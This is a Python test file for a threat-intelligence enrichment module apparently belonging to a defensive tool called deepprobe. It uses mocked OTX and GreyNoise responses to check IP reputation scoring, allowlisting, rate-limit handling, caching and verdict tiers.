def test_reputation_without_any_key_uses_otx_and_greynoise(monkeypatch, tmp_path):
    from deepprobe import enrichment
    import requests
    for k in ("ABUSECH_AUTH_KEY", "OTX_API_KEY", "GREYNOISE_API_KEY"):
        monkeypatch.delenv(k, raising=False)
    otx = {
        "203.0.113.10": {"pulse_info": {"count": 7, "pulses": [{"malware_families": [{"display_name": "Cobalt Strike"}]}]},
                         "country_code": "NL"},
        "203.0.113.11": {"pulse_info": {"count": 1, "pulses": []}},
        "8.8.8.8": {"pulse_info": {"count": 50, "pulses": []}, "validation": [{"source": "whitelist"}]},
    }
    gn = {"203.0.113.10": {"classification": "malicious", "noise": True, "riot": False},
          "8.8.8.8": {"classification": "benign", "riot": True, "name": "Google Public DNS"}}
    monkeypatch.setattr(requests, "get", _fake_services(otx, gn))
    cfg = tmp_path / "feeds.yaml"
    cfg.write_text("feeds: []\n")
    e = enrichment.Enricher(online=True, feeds_file=cfg)
    bad = e.lookup("203.0.113.10")              # OTX 7 pulses (+5) + GreyNoise malicious (+6)
    assert bad["reputation"] == "Malicious" and bad["country"] == "NL"
    assert "Cobalt Strike" in bad["osint_labels"] and "greynoise" in bad["osint_sources"]
    assert e.lookup("203.0.113.11")["reputation"] == "Unknown"      # one crowd report alone is not enough
    good = e.lookup("8.8.8.8")                   # in many pulses, but allowlisted and a known business service
    assert good["reputation"] == "Benign" and "Google Public DNS" in good["osint_labels"]


def test_otx_alone_is_never_malicious_and_rate_limits_switch_service_off(monkeypatch, tmp_path, capsys):
    from deepprobe import enrichment
    import requests
    monkeypatch.delenv("GREYNOISE_API_KEY", raising=False)
    otx = {"198.51.100.20": {"pulse_info": {"count": 40, "pulses": []}}}
    calls = []
    base = _fake_services(otx, {"198.51.100.20": _Resp(429), "198.51.100.21": _Resp(429)})

    def get(url, **kw):
        calls.append(url)
        return base(url, **kw)
    monkeypatch.setattr(requests, "get", get)
    cfg = tmp_path / "feeds.yaml"
    cfg.write_text("feeds: []\n")
    e = enrichment.Enricher(online=True, feeds_file=cfg)
    assert e.lookup("198.51.100.20")["reputation"] == "Suspicious"
    e.lookup("198.51.100.21")
    assert sum("greynoise" in c for c in calls) == 1          # stopped after the daily-limit answer
    assert "greynoise lookups stopped" in capsys.readouterr().out
    e.lookup("198.51.100.20")
    assert sum("otx" in c for c in calls) == 2                 # second lookup of the same IP is cached


def test_suspicious_reputation_is_not_confirmed():
    from deepprobe.verdict import tier_of
    f = {"id": "suspicious_network_malicious_ip", "weight": 10,
         "evidence": [{"ip": "203.0.113.5", "reputation": "Suspicious"}]}
    assert tier_of(f) == "suspicious"
    f["evidence"].append({"ip": "203.0.113.6", "reputation": "Malicious"})
    assert tier_of(f) == "confirmed"
